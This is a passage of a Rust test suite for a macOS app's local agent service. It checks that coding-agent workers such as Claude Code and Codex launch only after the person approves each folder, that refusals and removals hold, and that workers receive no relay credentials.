      printf '{"type":"event","event":{"kind":"text","delta":"script=%s|worker=%s|bin=%s|acp=%s|fence=%s|markers=%s|closed=%s|cwd=%s|local=%s|id=%s|relay=%s|token=%s|dev=%s|origin=%s|restricted=%s|mode=%s|folder=%s"}}\n' "$(basename "$0")" "${LOCAL_AGENT_WORKER:-none}" "${LOCAL_AGENT_WORKER_BIN:-none}" "${LOCAL_AGENT_ACP_DIR:-none}" "${LOCAL_AGENT_FENCE_DIR:-none}" "$( [ -f "${LOCAL_AGENT_FENCE_DIR:-/none}/$LOCAL_AGENT_JOB_ID" ] && [ -f "${LOCAL_AGENT_FENCE_DIR:-/none}/$LOCAL_AGENT_JOB_ID.open" ] && echo yes || echo no )" "${LOCAL_AGENT_CLOSED_PORTS-none}" "$(pwd -P)" "${LOCAL_AGENT_LOCAL_MODEL_BASE_URL:-none}" "${LOCAL_AGENT_LOCAL_MODEL_ID:-none}" "${LOCAL_AGENT_MODEL_BASE_URL:-none}" "${LOCAL_AGENT_MODEL_TOKEN:-none}" "${LOCAL_AGENT_DEV_ENV_FILE:-none}" "${LOCAL_AGENT_API_ORIGIN:-none}" "${LOCAL_AGENT_RESTRICTED:-none}" "${LOCAL_AGENT_MODE:-none}" "${LOCAL_AGENT_FOLDER:-none}"
      printf '{"type":"event","event":{"kind":"status","status":"waiting"}}\n'
      ;;
    *'"type":"token"'*)
      printf '{"type":"event","event":{"kind":"message","text":"got a token"}}\n'
      ;;
    *'"type":"send"'*)
      t=$(printf '%s' "$line" | sed 's/.*"text":"\([^"]*\)".*/\1/')
      printf '{"type":"event","event":{"kind":"message","text":"ran %s"}}\n' "$t"
      ;;
    *'"type":"stop"'*)
      printf '{"type":"event","event":{"kind":"status","status":"cancelled"}}\n'
      exit 0
      ;;
  esac
done
"#;

    const TOKEN: &str = "tok-test-0123456789abcdef";

    struct Rig {
        svc: LocalAgentService,
        rec: Arc<Recorder>,
        _dir: tempfile::TempDir,
        base: PathBuf,
        launch: LaunchConfig,
        grant: String,
        /// What the stand-in for the port check finds.
        servers: Arc<Mutex<Vec<Detected>>>,
        looks: Arc<AtomicUsize>,
        /// The fence's steps as the actor took them, in order (the real
        /// sweep runs; the login return is only recorded).
        fence_calls: Arc<Mutex<Vec<String>>>,
        logins: Arc<Mutex<Vec<super::super::fence::LoginReturn>>>,
        /// The setup checks' answers (sign-in, test message): passed unless set.
        probe_answers: Arc<Mutex<(Result<(), String>, Result<(), String>)>>,
        /// The setup checks run, in order: (check, agent).
        probes: Arc<Mutex<Vec<(super::super::setup::Probe, String)>>>,
        /// Set: the checks run the bundle's adapter (the stand-in) for real.
        real_probes: Arc<std::sync::atomic::AtomicBool>,
    }

    fn rig_with(model_json: Option<&str>) -> Rig {
        rig_tuned(model_json, |_| {})
    }

    /// `tune`: the timing, before the actor starts.
    fn rig_tuned(model_json: Option<&str>, tune: impl FnOnce(&mut Timing)) -> Rig {
        rig_seeded(model_json, tune, |_| {})
    }

    /// `seed`: what the last run of the app left in the rig's folder, before
    /// the actor starts.
    fn rig_seeded(model_json: Option<&str>, tune: impl FnOnce(&mut Timing), seed: impl FnOnce(&Path)) -> Rig {
        let dir = tempfile::tempdir().unwrap();
        let base = std::fs::canonicalize(dir.path()).unwrap();
        let root = base.join("data/local-agent");
        let home = base.join("home");
        std::fs::create_dir_all(home.join("project")).unwrap();
        std::fs::create_dir_all(base.join("tmp")).unwrap();
        if let Some(json) = model_json {
            std::fs::create_dir_all(&root).unwrap();
            // `{base}`: the rig's own folder, for paths model.json names.
            std::fs::write(root.join(STORE_FILE), json.replace("{base}", base.to_str().unwrap())).unwrap();
        }
        seed(&base);
        let launch = launch_config(&base);
        std::fs::write(&launch.launcher, STAND_IN).unwrap();
        // The bundle's one adapter and its registry.
        std::fs::create_dir_all(base.join("agent/workers")).unwrap();
        std::fs::write(base.join("agent/workers/worker.sh"), STAND_IN).unwrap();
        std::fs::write(base.join("agent/workers/registry.json"), REGISTRY).unwrap();
        std::fs::write(
            base.join("agent/BUNDLE.json"),
            r#"{"capabilities":["local-model","workers"]}"#,
        )
        .unwrap();
        executable(&base.join("bin/claude"));
        executable(&base.join("bin/codex"));
        let paths = Paths {
            root: root.clone(),
            tmp_root: base.join("tmp"),
            home: home.clone(),
            protected: vec![base.join("data"), base.join("tmp")],
        };
        let resolver = Arc::new(Resolver::new(
            false,
            root.join("dev.json"),
            home.clone(),
            None,
            Arc::new(Runtime::new(RuntimeSpec::pinned(), root.join("runtime"), reqwest::Client::new())),
        ));
        let rec = Arc::new(Recorder::default());
        let mut timing = Timing {
            stop_term_after: Duration::from_millis(300),
            stop_kill_after: Duration::from_millis(600),
            worker_confirm: Duration::from_secs(1),
            worker_backoff: BACKOFF,
            ..Timing::default()
        };
        tune(&mut timing);
        let (svc, mut actor) = LocalAgentService::with_host(rec.clone(), paths, timing, resolver, true);
        let servers = Arc::new(Mutex::new(Vec::new()));
        let looks = Arc::new(AtomicUsize::new(0));
        let (s, n) = (servers.clone(), looks.clone());
        actor.l4.detect = Arc::new(move || {
            n.fetch_add(1, Ordering::SeqCst);
            let found = s.lock().unwrap().clone();
            Box::pin(async move { found })
        });
        use super::super::fence;
        let fence_calls = Arc::new(Mutex::new(Vec::new()));
        let logins = Arc::new(Mutex::new(Vec::new()));
        let jobs = root.join("jobs");
        let (calls, seen, jobs_at) = (fence_calls.clone(), rec.clone(), jobs.clone());
        let (calls2, got, jobs_at2) = (fence_calls.clone(), logins.clone(), jobs);
        actor.fence = fence::Ops {
            sweep: Arc::new(move |dir: &Path, job: &str, scope: fence::Scope| {
                let branches = seen
                    .events
                    .lock()
                    .unwrap()
                    .iter()
                    .filter(|e| e.job_id == job && e.event["kind"] == "branch")
                    .count();
                calls.lock().unwrap().push(format!(
                    "sweep {scope:?} branches={branches} folder={}",
                    jobs_at.join(job).exists()
                ));
                fence::sweep(dir, job, scope)
            }),
            return_logins: Arc::new(move |job: &str, run: &fence::LoginReturn| {
                calls2.lock().unwrap().push(format!("logins folder={}", jobs_at2.join(job).exists()));
                got.lock().unwrap().push(run.clone());
            }),
        };
        let probe_answers = Arc::new(Mutex::new((Ok(()), Ok(()))));
        let probes = Arc::new(Mutex::new(Vec::new()));
        let real_probes = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let (answers, ran, real) = (probe_answers.clone(), probes.clone(), real_probes.clone());
        actor.l4.fake_probe = Some(Arc::new(move |probe, worker: &str| {
            ran.lock().unwrap().push((probe, worker.to_string()));
            if real.load(Ordering::SeqCst) {
                return None;
            }
            let a = answers.lock().unwrap();
            Some(match probe {
                super::super::setup::Probe::SignIn => a.0.clone(),
                super::super::setup::Probe::Turn => a.1.clone(),
            })
        }));
        tokio::spawn(actor.run());
        Rig {
            svc,
            rec,
            _dir: dir,
            base,
            launch,
            grant: String::new(),
            servers,
            looks,
            fence_calls,
            logins,
            probe_answers,
            probes,
            real_probes,
        }
    }

    async fn rig() -> Rig {
        let mut rig = rig_with(None);
        rig.grant = rig.svc.add_grant(rig.base.join("home/project"), GrantMode::Read).await.unwrap().id;
        rig
    }

    impl Rig {
        fn args(&self, worker: Option<&str>) -> StartArgs {
            StartArgs {
                grant_id: self.grant.clone(),
                request: "fix the bug".into(),
                model_token: Some(TOKEN.into()),
                worker: worker.map(str::to_string),
                ..StartArgs::default()
            }
        }

        async fn start(&self, worker: Option<&str>) -> Result<String, String> {
            self.svc
                .start_with(self.args(worker), self.launch.clone())
                .await
                .map(|r| r.job_id)
        }

        async fn resume(&self, id: &str) -> Result<StartResult, String> {
            self.svc
                .resume_with(id.into(), Some(TOKEN.into()), self.launch.clone())
                .await
        }

        /// What the stand-in said it was given, by key.
        async fn given(&self, job: &str, nth: usize) -> BTreeMap<String, String> {
            let deadline = tokio::time::Instant::now() + Duration::from_secs(10);
            loop {
                let texts: Vec<String> = self
                    .rec
                    .events
                    .lock()
                    .unwrap()
                    .iter()
                    .filter(|e| e.job_id == job && e.event["kind"] == "text")
                    .map(|e| e.event["delta"].as_str().unwrap().to_string())
                    .collect();
                if let Some(t) = texts.get(nth) {
                    return t
                        .split('|')
                        .filter_map(|kv| kv.split_once('='))
                        .map(|(k, v)| (k.to_string(), v.to_string()))
                        .collect();
                }
                assert!(tokio::time::Instant::now() < deadline, "no text #{nth} from {job}");
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
        }

        async fn waiting(&self, job: &str) {
            self.rec
                .wait_for("waiting", |e| e.job_id == job && e.event["status"] == "waiting")
                .await;
        }

        async fn exit_of(&self, job: &str) -> EventPayload {
            self.rec
                .wait_for("the exit", |e| e.job_id == job && e.event["reason"].is_string())
                .await
        }

        fn fence_calls(&self) -> Vec<String> {
            self.fence_calls.lock().unwrap().clone()
        }

        fn on_disk(&self) -> Stored {
            Stored::load(&self.base.join("data/local-agent").join(STORE_FILE))
        }

        fn jobs_on_disk(&self) -> StateFile {
            StateFile::load(&self.base.join("data/local-agent/state.json")).unwrap()
        }

        /// The watcher's look, as if it had just run.
        async fn found(&self, servers: Vec<Detected>, clis: &[&str]) {
            *self.servers.lock().unwrap() = servers.clone();
            self.svc
                .cmds
                .send(super::super::Cmd::Workers(Cmd::Found(Found {
                    caps: BOTH,
                    servers: Some(servers),
                    registry: Some(registry()),
                    clis: clis.iter().map(|c| c.to_string()).collect(),
                })))
                .unwrap();
            // Ordered behind the message above.
            self.svc.models().await.unwrap();
        }

        /// Settings › Model providers' remove: every yes for `worker` taken back.
        async fn remove(&self, worker: &str) {
            assert_eq!(self.svc.background_request(worker.into(), false).await.unwrap(), CONFIRMED);
        }

        /// Settings' one-click setup, on the rig's bundle.
        async fn set_up(&self, worker: &str) -> Result<String, String> {
            self.svc.background_setup(worker.into(), self.launch.clone()).await
        }

        async fn choose_local(&self, model: &str) {
            self.found(vec![found(LocalServer::Ollama, true, &[model])], &[]).await;
            self.svc.set_model(local(LocalServer::Ollama, model)).await.unwrap();
        }
    }

    #[tokio::test]
    async fn an_installed_worker_is_allowed_by_default_then_runs_its_adapter_without_the_relay() {
        let rig = rig().await;
        // Nothing to tick (2026-12-09): listed in the registry and installed.
        rig.found(vec![], &["claude-code"]).await;
        assert!(rig.on_disk().legacy_allowed_workers.is_empty(), "no yes stored for it");
        assert_eq!(
            rig.svc.status().await.unwrap().workers,
            vec![WorkerOffer {
                id: "claude-code".into(),
                label: "Claude Code".into(),
                ..WorkerOffer::default()
            }],
            "the page may name it"
        );

        let id = rig.start(Some("claude-code")).await.unwrap();
        let got = rig.given(&id, 0).await;
        assert_eq!(got["script"], "worker.sh", "the one adapter");
        assert_eq!(got["worker"], "claude-code");
        assert_eq!(got["bin"], rig.base.join("bin/claude").display().to_string());
        assert_eq!(got["acp"], "none", "no third-party adapters' folder any more");
        // Its fence markers, made before it was spawned, outside every job's folder.
        assert_eq!(got["fence"], rig.base.join("data/local-agent/fence").display().to_string());
        assert_eq!(got["markers"], "yes", "both markers existed when the adapter started");
        assert_eq!(got["cwd"], rig.base.join("data/local-agent/jobs").join(&id).display().to_string());
        for k in ["relay", "token", "dev", "local", "origin"] {
            assert_eq!(got[k], "none", "{k}: a worker uses its vendor, not the relay or the session token");
        }
        assert_eq!(got["closed"], "", "no listener of ours runs yet");
        let eve = rig.start(None).await.unwrap();
        let theirs = rig.given(&eve, 0).await;
        assert_eq!((theirs["fence"].as_str(), theirs["markers"].as_str()), ("none", "no"), "eve's launcher has none");
        assert_eq!(theirs["closed"], "none", "nor closed ports");
        assert_eq!(rig.jobs_on_disk().job(&id).unwrap().worker.as_deref(), Some("claude-code"));
        // Same stop handling as eve's launcher; a resume brings the same worker back.
        rig.waiting(&id).await;
        rig.svc.stop(id.clone()).await.unwrap();
        rig.exit_of(&id).await;
        rig.resume(&id).await.unwrap();
        assert_eq!(rig.given(&id, 1).await["script"], "worker.sh");
        let mut other = rig.args(Some("codex"));
        other.job_id = Some(id.clone());
        assert_eq!(
            rig.svc.start_with(other, rig.launch.clone()).await.unwrap_err(),
            "this job runs on Claude Code"
        );
    }

    const SAID_NO: &str = "Claude Code didn't run: the person said no on this Mac";
    /// The rigs' hold-off after a no.
    const BACKOFF: Duration = Duration::from_millis(300);

    async fn past_the_backoff() {
        tokio::time::sleep(BACKOFF + Duration::from_millis(100)).await;
    }

    #[tokio::test]
    async fn every_worker_launch_waits_for_a_yes_on_the_mac_and_a_no_runs_nothing() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        let args = StartArgs {
            job_id: Some(uuid::Uuid::new_v4().to_string()),
            ..rig.args(Some("claude-code"))
        };
        rig.rec.answers.lock().unwrap().push_back(false);
        assert_eq!(
            rig.svc.start_with(args.clone(), rig.launch.clone()).await.unwrap_err(),
            SAID_NO
        );
        let asked = rig.rec.asked.lock().unwrap().clone();
        assert_eq!(asked.len(), 1);
        assert_eq!(asked[0].title, "Let Claude Code work in project?");
        let folder = rig.base.join("home/project").display().to_string();
        assert!(
            asked[0].body.contains(&format!("run your own Claude Code, on your own account and with network access, in {folder}"))
                && asked[0].body.contains("Its task: \u{201C}fix the bug\u{201D}"),
            "{}",
            asked[0].body
        );
        assert_eq!(asked[0].allow, "Run Claude Code");
        assert!(rig.jobs_on_disk().jobs.is_empty(), "nothing recorded");
        assert!(rig.rec.events.lock().unwrap().is_empty(), "nothing ran");

        assert!(rig.on_disk().worker_folders.is_empty(), "a no is never remembered");

        // A yes (once the no's hold-off is over): it runs, with no banner, and
        // is remembered for Claude Code in this folder, by its realpath.
        past_the_backoff().await;
        let id = rig.svc.start_with(args, rig.launch.clone()).await.unwrap().job_id;
        assert_eq!(rig.given(&id, 0).await["script"], "worker.sh");
        assert!(rig.rec.notices.lock().unwrap().is_empty());
        assert_eq!(
            rig.on_disk().worker_folders,
            vec![serde_json::json!({ "worker": "claude-code", "folder": folder })]
        );
        // Its resume asks nothing, and tells nothing new (told within the day).
        rig.waiting(&id).await;
        rig.svc.stop(id.clone()).await.unwrap();
        rig.exit_of(&id).await;
        rig.resume(&id).await.unwrap();
        assert_eq!(rig.given(&id, 1).await["script"], "worker.sh");
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 2);
        assert!(rig.rec.notices.lock().unwrap().is_empty());
        // A new job there, read or edit alike, asks nothing: it is told, naming the agent.
        let next = rig.start(Some("claude-code")).await.unwrap();
        assert_eq!(rig.given(&next, 0).await["worker"], "claude-code");
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 2, "not asked again");
        assert_eq!(
            rig.rec.notices.lock().unwrap()[0].0,
            "Claude Code started in project for Native Intelligence"
        );
        // eve's jobs aren't asked; the person is told instead.
        let eve = rig.start(None).await.unwrap();
        rig.waiting(&eve).await;
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 2);
        assert_eq!(rig.rec.notices.lock().unwrap().len(), 2);
        assert_eq!(rig.rec.notices.lock().unwrap()[1].0, "Agent started in project");
    }

    #[tokio::test]
    async fn a_worker_confirm_nobody_answers_is_a_no_and_one_is_up_at_a_time() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.rec.hold.store(true, Ordering::SeqCst);
        let meanwhile = async {
            let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
            let asking = |v: &TrayView| v.jobs.iter().any(|j| j.state == super::super::TrayJobState::Asking);
            while !rig.rec.last_tray().is_some_and(|v| asking(&v)) {
                assert!(tokio::time::Instant::now() < deadline, "the tray never said it waits for the person");
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            // Another worker's start is refused while the confirm is up; eve's isn't.
            let worker = rig.start(Some("claude-code")).await;
            let eve = rig.start(None).await;
            (worker, eve)
        };
        let (first, (second, eve)) = tokio::join!(rig.start(Some("claude-code")), meanwhile);
        assert_eq!(second.unwrap_err(), super::super::starts::ONE_CONFIRM);
        assert!(eve.is_ok(), "{eve:?}");
        assert_eq!(
            first.unwrap_err(),
            "Claude Code didn't run: nobody answered on this Mac within 1 s"
        );
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 1);
        let jobs = rig.jobs_on_disk().jobs;
        assert_eq!(jobs.len(), 1, "only eve's job: {jobs:?}");
        assert_eq!(jobs[0].worker, None);
        // The slot is free again: once the hold-off is over, the next is asked.
        rig.rec.hold.store(false, Ordering::SeqCst);
        past_the_backoff().await;
        rig.start(Some("claude-code")).await.unwrap();
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 2);
    }

    #[tokio::test]
    async fn a_stop_while_the_person_is_asked_wins_over_their_yes() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.rec.hold.store(true, Ordering::SeqCst);
        let id = uuid::Uuid::new_v4().to_string();
        let args = StartArgs {
            job_id: Some(id.clone()),
            ..rig.args(Some("claude-code"))
        };
        let meanwhile = async {
            let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
            while rig.rec.open.lock().unwrap().is_empty() {
                assert!(tokio::time::Instant::now() < deadline, "never asked");
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            rig.svc.stop(id.clone()).await.unwrap();
            let yes = rig.rec.open.lock().unwrap().pop().unwrap();
            let _ = yes.send(true);
        };
        let (started, ()) = tokio::join!(rig.svc.start_with(args, rig.launch.clone()), meanwhile);
        assert_eq!(started.unwrap_err(), "stopped before it started");
        assert!(rig.jobs_on_disk().jobs.is_empty() && rig.rec.events.lock().unwrap().is_empty());
        // The person did say yes, and nothing was taken back: remembered.
        assert_eq!(rig.on_disk().worker_folders.len(), 1);
    }

    #[tokio::test]
    async fn a_yes_after_the_agent_was_switched_off_is_not_remembered() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.rec.hold.store(true, Ordering::SeqCst);
        let meanwhile = async {
            let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
            while rig.rec.open.lock().unwrap().is_empty() {
                assert!(tokio::time::Instant::now() < deadline, "never asked");
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            // Removed in Settings while the confirm is up, then "Run".
            rig.remove("claude-code").await;
            let yes = rig.rec.open.lock().unwrap().pop().unwrap();
            let _ = yes.send(true);
        };
        let (started, ()) = tokio::join!(rig.start(Some("claude-code")), meanwhile);
        assert!(started.is_err(), "it doesn't run");
        assert!(rig.on_disk().worker_folders.is_empty(), "and the folder isn't brought back");
        rig.rec.hold.store(false, Ordering::SeqCst);
        rig.start(Some("claude-code")).await.unwrap();
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 2, "asked afresh");
    }

    #[tokio::test]
    async fn removing_holds_even_when_it_cant_be_saved() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        let id = rig.start(Some("claude-code")).await.unwrap();
        rig.waiting(&id).await;
        assert_eq!(rig.on_disk().worker_folders.len(), 1, "the folder's yes is remembered");
        // The save's temp file can't be written: a folder is in its place.
        std::fs::create_dir_all(rig.base.join("data/local-agent").join(format!("{STORE_FILE}.tmp"))).unwrap();
        rig.remove("claude-code").await;
        assert_eq!(rig.on_disk().worker_folders.len(), 1, "on disk as it was");
        rig.exit_of(&id).await;
        // Forgotten in memory: the next start asks again.
        rig.start(Some("claude-code")).await.unwrap();
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 2, "asked again, the yes taken back for this run");
    }

    #[tokio::test]
    async fn worker_folders_that_arent_a_list_fail_closed() {
        let mut rig = rig_with(Some(r#"{"allowedWorkers":["claude-code"],"workerFolders":5}"#));
        rig.grant = rig.svc.add_grant(rig.base.join("home/project"), GrantMode::Read).await.unwrap().id;
        rig.found(vec![], &["claude-code"]).await;
        assert!(rig.svc.status().await.unwrap().workers.is_empty(), "an unreadable model.json: nothing offered");
        assert!(rig.start(Some("claude-code")).await.is_err());
        assert!(rig.rec.asked.lock().unwrap().is_empty() && rig.rec.events.lock().unwrap().is_empty(), "nothing ran");
    }

    async fn snapshot_job(rig: &Rig, id: &str) -> Option<super::super::JobSummary> {
        let snap = rig.svc.ask(|reply| super::super::Cmd::Snapshot { reply }).await.unwrap();
        snap.jobs.into_iter().find(|j| j.id == id)
    }

    #[tokio::test]
    async fn a_worker_takes_follow_ups_for_as_long_as_it_lives_and_its_revival_isnt_asked() {
        let mut rig = rig_tuned(None, |t| t.idle_check_every = Duration::from_secs(3600));
        rig.grant = rig.svc.add_grant(rig.base.join("home/project"), GrantMode::Read).await.unwrap().id;
        rig.found(vec![], &["claude-code"]).await;
        let id = rig.start(Some("claude-code")).await.unwrap();
        rig.waiting(&id).await;
        tokio::time::sleep(Duration::from_millis(300)).await;
        rig.svc.send(id.clone(), "and the docs".into(), "queue".into()).await.unwrap();
        rig.rec
            .wait_for("the follow-up", |e| e.job_id == id && e.event["text"] == "ran and the docs")
            .await;
        // Parked (idle, or the app quit): the message that revives it runs, unasked.
        rig.svc.stop(id.clone()).await.unwrap();
        rig.exit_of(&id).await;
        let message = super::super::ResumeMessage {
            text: "now the tests".into(),
            policy: "queue".into(),
        };
        rig.svc
            .resume_as(id.clone(), Some(TOKEN.into()), None, Some(message), rig.launch.clone())
            .await
            .unwrap();
        rig.rec
            .wait_for("the revived message", |e| e.job_id == id && e.event["text"] == "ran now the tests")
            .await;
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 1, "asked once, at its first launch");
        assert!(rig.rec.notices.lock().unwrap().is_empty(), "confirmed, then a revival: never bannered");
    }

    #[tokio::test]
    async fn a_yes_is_for_that_agent_in_that_folder_only() {
        let rig = rig().await;
        let sub = rig.base.join("home/project/sub");
        let sibling = rig.base.join("home/other");
        std::fs::create_dir_all(&sub).unwrap();
        std::fs::create_dir_all(&sibling).unwrap();
        let sub = rig.svc.add_grant(sub, GrantMode::Read).await.unwrap().id;
        let sibling = rig.svc.add_grant(sibling, GrantMode::Read).await.unwrap().id;
        rig.found(vec![], &["claude-code", "codex"]).await;
        rig.start(Some("claude-code")).await.unwrap();
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 1);
        rig.start(Some("claude-code")).await.unwrap();
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 1, "same agent, same folder: not asked");
        // Another agent in the same folder is asked.
        rig.start(Some("codex")).await.unwrap();
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 2);
        assert_eq!(rig.rec.asked.lock().unwrap()[1].title, "Let Codex work in project?");
        // A sub-folder, and another folder, are asked.
        for grant in [sub, sibling] {
            let args = StartArgs {
                grant_id: grant,
                ..rig.args(Some("claude-code"))
            };
            rig.svc.start_with(args, rig.launch.clone()).await.unwrap();
        }
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 4);
    }

    #[tokio::test]
    async fn removing_a_worker_forgets_its_folders_and_stops_its_jobs() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code", "codex"]).await;
        let first = rig.start(Some("claude-code")).await.unwrap();
        let other = rig.start(Some("codex")).await.unwrap();
        assert_eq!(rig.on_disk().worker_folders.len(), 2);
        rig.waiting(&first).await;
        rig.waiting(&other).await;
        rig.remove("claude-code").await;
        let folders = rig.on_disk().worker_folders;
        assert_eq!(folders.len(), 1, "Codex's yes stays: {folders:?}");
        assert_eq!(folders[0]["worker"], "codex");
        rig.exit_of(&first).await;
        assert!(
            !rig.rec.events.lock().unwrap().iter().any(|e| e.job_id == other && e.event["reason"].is_string()),
            "Codex's job runs on"
        );
        rig.start(Some("claude-code")).await.unwrap();
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 3, "asked afresh");
    }

    #[tokio::test]
    async fn a_remembered_yes_survives_a_relaunch_and_odd_entries_grant_nothing() {
        let mut rig = rig_with(Some(
            r#"{"allowedWorkers":["claude-code","codex"],"workerFolders":[
                {"worker":"claude-code","folder":"{base}/home/project"},
                {"worker":"Codex","folder":"{base}/home/project"},
                {"worker":"codex","folder":"home/project"},
                {"worker":"codex","folder":"{base}/home/x/../project"},
                {"worker":"codex"},
                "junk",
                7
            ]}"#,
        ));
        rig.grant = rig.svc.add_grant(rig.base.join("home/project"), GrantMode::Read).await.unwrap().id;
        rig.found(vec![], &["claude-code", "codex"]).await;
        rig.start(Some("claude-code")).await.unwrap();
        assert!(rig.rec.asked.lock().unwrap().is_empty(), "the yes from before the relaunch counts");
        assert_eq!(rig.rec.notices.lock().unwrap()[0].0, "Claude Code started in project for Native Intelligence");
        rig.start(Some("codex")).await.unwrap();
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 1, "no odd entry is a yes for Codex");
        assert_eq!(rig.on_disk().worker_folders.len(), 8, "odd entries are kept as they are, never dropped or used");
    }

    #[test]
    fn a_remembered_folder_is_a_realpath_and_a_link_put_in_its_place_isnt_it() {
        let dir = tempfile::tempdir().unwrap();
        let base = std::fs::canonicalize(dir.path()).unwrap();
        let site = base.join("site");
        std::fs::create_dir_all(&site).unwrap();
        let site_s = site.to_str().unwrap();
        assert_eq!(yes_folder(site_s).as_deref(), Some(site_s));
        // A link to it is not the folder a grant names (grants are realpaths).
        let link = base.join("link");
        std::os::unix::fs::symlink(&site, &link).unwrap();
        assert_eq!(yes_folder(link.to_str().unwrap()), None);
        // Deleted and made again at the same path: the yes is for the path,
        // so it still holds (by design).
        let kept = Stored {
            worker_folders: vec![serde_json::json!({ "worker": "claude-code", "folder": site_s })],
            ..Stored::default()
        };
        std::fs::remove_dir_all(&site).unwrap();
        std::fs::create_dir_all(&site).unwrap();
        assert!(yes_folder(site_s).is_some_and(|f| kept.remembers("claude-code", &f)));
        // The folder replaced by a link to somewhere else after the yes.
        let elsewhere = base.join("elsewhere");
        std::fs::create_dir_all(&elsewhere).unwrap();
        std::fs::rename(&site, base.join("site-old")).unwrap();
        std::os::unix::fs::symlink(&elsewhere, &site).unwrap();
        assert_eq!(yes_folder(site_s), None, "now resolves elsewhere: no yes");
        let stored = Stored {
            worker_folders: vec![serde_json::json!({ "worker": "claude-code", "folder": site_s })],
            ..Stored::default()
        };
        assert!(stored.remembers("claude-code", site_s));
        assert!(!stored.remembers("codex", site_s), "bound to the worker id");
        assert!(!stored.remembers("claude-code", &format!("{site_s}/sub")), "not a sub-folder");
        assert!(!stored.remembers("claude-code", base.to_str().unwrap()), "not a parent");
        for odd in [
            serde_json::json!({ "worker": "claude-code", "folder": "relative/site" }),
            serde_json::json!({ "worker": "claude-code", "folder": format!("{site_s}/../site") }),
            serde_json::json!({ "worker": "claude-code", "folder": format!("{site_s}/./x") }),
            serde_json::json!({ "worker": "Claude Code", "folder": site_s }),
            serde_json::json!({ "worker": "claude-code", "folder": 7 }),
            serde_json::json!({ "folder": site_s }),
            serde_json::json!(["claude-code", site_s]),
            serde_json::json!(null),
        ] {
            assert_eq!(remembered_yes(&odd), None, "{odd}");
        }
    }

    #[tokio::test]
    async fn after_a_no_the_folder_isnt_asked_again_for_a_while() {
        let rig = rig().await;
        std::fs::create_dir_all(rig.base.join("home/other")).unwrap();
        let other = rig.svc.add_grant(rig.base.join("home/other"), GrantMode::Read).await.unwrap().id;
        rig.found(vec![], &["claude-code"]).await;
        rig.rec.answers.lock().unwrap().push_back(false);
        assert_eq!(rig.start(Some("claude-code")).await.unwrap_err(), SAID_NO);
        let err = rig.start(Some("claude-code")).await.unwrap_err();
        assert!(
            err.starts_with(
                "a coding agent wasn't allowed in this folder on this Mac a few minutes ago, so this didn't run and \
                 won't be tried again"
            ),
            "{err}"
        );
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 1, "not asked again");
        // Another folder is asked; eve's jobs aren't held off at all.
        let elsewhere = StartArgs {
            grant_id: other,
            ..rig.args(Some("claude-code"))
        };
        rig.svc.start_with(elsewhere, rig.launch.clone()).await.unwrap();
        rig.start(None).await.unwrap();
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 2);
        past_the_backoff().await;
        rig.start(Some("claude-code")).await.unwrap();
        assert_eq!(rig.rec.asked.lock().unwrap().len(), 3);
    }

    #[tokio::test]
    async fn a_job_waiting_on_its_confirm_is_reported_live() {
        let rig = rig().await;
        rig.found(vec![], &["claude-code"]).await;
        rig.rec.hold.store(true, Ordering::SeqCst);
        let id = uuid::Uuid::new_v4().to_string();
        let args = StartArgs {
            job_id: Some(id.clone()),
            ..rig.args(Some("claude-code"))
        };
        let meanwhile = async {
            let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
            while rig.rec.open.lock().unwrap().is_empty() {
                assert!(tokio::time::Instant::now() < deadline, "never asked");
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            // A new job, with no record yet: the relay keeps its lease.
            let job = snapshot_job(&rig, &id).await.expect("listed while asked");
            let _ = rig.rec.open.lock().unwrap().pop().unwrap().send(true);
            job
        };
        let (started, job) = tokio::join!(rig.svc.start_with(args, rig.launch.clone()), meanwhile);
        started.unwrap();
        assert!(job.live && job.status == super::super::state::JobStatus::Starting, "{job:?}");
        assert_eq!((job.worker.as_deref(), job.request.as_str()), (Some("claude-code"), "fix the bug"));
        assert_eq!(snapshot_job(&rig, &id).await.unwrap().worker.as_deref(), Some("claude-code"));
    }

    #[test]
    fn lsof_lists_the_listening_pids() {
        assert_eq!(lsof_pids("p71655\nf3\np42\nf7\np42\nf9\n"), vec![42, 71655]);
        assert!(lsof_pids("").is_empty());
        assert!(lsof_pids("pnope\np0\nf3\n").is_empty());
    }

    #[test]
    fn each_server_is_known_by_its_port_and_its_makers_signature() {
        for s in LocalServer::ALL {
            assert!(s.base_url().contains(&format!(":{}/", s.port())), "{}", s.base_url());
            assert!(s
                .requirement()
                .starts_with("anchor apple generic and certificate leaf[subject.OU] = \""));
        }
        assert!(LocalServer::Ollama.requirement().ends_with("\"3MU9H2V9Y9\""));
        assert!(LocalServer::LmStudio.requirement().ends_with("\"D65G88RHWN\""));
    }

    #[tokio::test]
    async fn a_port_counts_only_while_whoever_listens_there_meets_the_requirement() {
        // This test binary listens: no maker's Developer ID, not even Apple's.
